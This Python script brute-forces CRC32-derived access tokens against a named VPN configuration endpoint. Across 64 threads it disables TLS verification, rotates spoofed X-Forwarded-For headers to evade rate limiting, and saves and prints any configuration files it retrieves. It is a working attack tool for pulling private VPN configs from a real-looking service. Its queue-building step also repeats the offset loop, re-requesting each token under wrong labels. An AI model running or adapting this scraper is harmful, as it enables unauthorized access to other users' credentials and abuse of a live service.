import os, sys, zlib, time, threading, urllib.request, ssl, collections, random

START   = int(os.environ.get('START','1'))
COUNT   = int(os.environ.get('COUNT','12'))
DUR     = int(os.environ.get('DUR','1200'))
SHARD   = int(os.environ.get('SHARD','0'))
MODE    = os.environ.get('MODE','hunt')          # hunt=continuous passes; sweep=one pass
WORKERS = int(os.environ.get('WORKERS','64'))
URL     = "https://vpnzy.cardtonic.com/cnf/"

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def tok(cid, off):
    u = zlib.crc32(f"{cid}-{off}".encode()) & 0xffffffff
    s = u - 0x100000000 if u >= 0x80000000 else u
    return format(abs(s), 'x')

cands = [(cid, tok(cid, off)) for cid in range(START, START+COUNT) for off in range(1000)]
print(f"[shard {SHARD}] mode={MODE} cids={START}..{START+COUNT-1} cands={len(cands)} workers={WORKERS} dur={DUR}", flush=True)

lock = threading.Lock()
cnt = collections.Counter()
hits = []
start = time.time()
stop = False

def fetch(cid, off, token):
    xff = f"10.8.0.{1 + ((cid + off) % 254)}"
    req = urllib.request.Request(URL + token, headers={
        "Accept": "application/json",
        "User-Agent": "curl/8.0",
        "X-Forwarded-For": xff,
    })
    try:
        with urllib.request.urlopen(req, timeout=20, context=ctx) as r:
            body = r.read()
            return r.status, body
    except urllib.error.HTTPError as e:
        return e.code, b""
    except Exception as e:
        return -1, b""

def work(queue):
    global stop
    while True:
        try:
            cid, off, token = queue.pop()
        except IndexError:
            return
        if time.time() - start > DUR:
            stop = True
        st, body = fetch(cid, off, token)
        with lock:
            cnt[st] += 1
            if st not in (404, -1, 403, 429):
                line = f"HIT status={st} cid={cid} off={off} tok={token}"
                print(line, flush=True)
                hits.append(line)
                if st == 200:
                    fn = f"config_cid{cid}_{token}.conf"
                    with open(fn, 'wb') as f:
                        f.write(body)
                    print(f"CONFIG_SAVED {fn} bytes={len(body)}", flush=True)
                    try:
                        print("CONFIG_HEAD " + body[:400].decode('utf-8','replace'), flush=True)
                    except Exception:
                        pass

# shared queue (reverse so pop() takes first)
queue = [(cid, off, c) for (cid, c) in cands for off in range(1000)]
objs = []
def run_pass():
    global queue
    queue = [(cid, off, c) for (cid, c) in cands for off in range(1000)]
    queue.reverse()
    ths = [threading.Thread(target=work, args=(queue,)) for _ in range(WORKERS)]
    for t in ths: t.start()
    for t in ths: t.join()

passes = 0
while True:
    run_pass()
    passes += 1
    el = time.time() - start
    print(f"[shard {SHARD}] pass {passes} done t={el:.0f}s statuses={dict(cnt)}", flush=True)
    if MODE != 'hunt' or el > DUR or stop:
        break

print(f"[shard {SHARD}] FINAL passes={passes} elapsed={time.time()-start:.0f}s statuses={dict(cnt)} hits={len(hits)}", flush=True)
with open(f"result_shard{SHARD}.txt", "w") as f:
    f.write(f"shard={SHARD} mode={MODE} cids={START}..{START+COUNT-1}\n")
    f.write(f"statuses={dict(cnt)}\n")
    for h in hits: f.write(h + "\n")
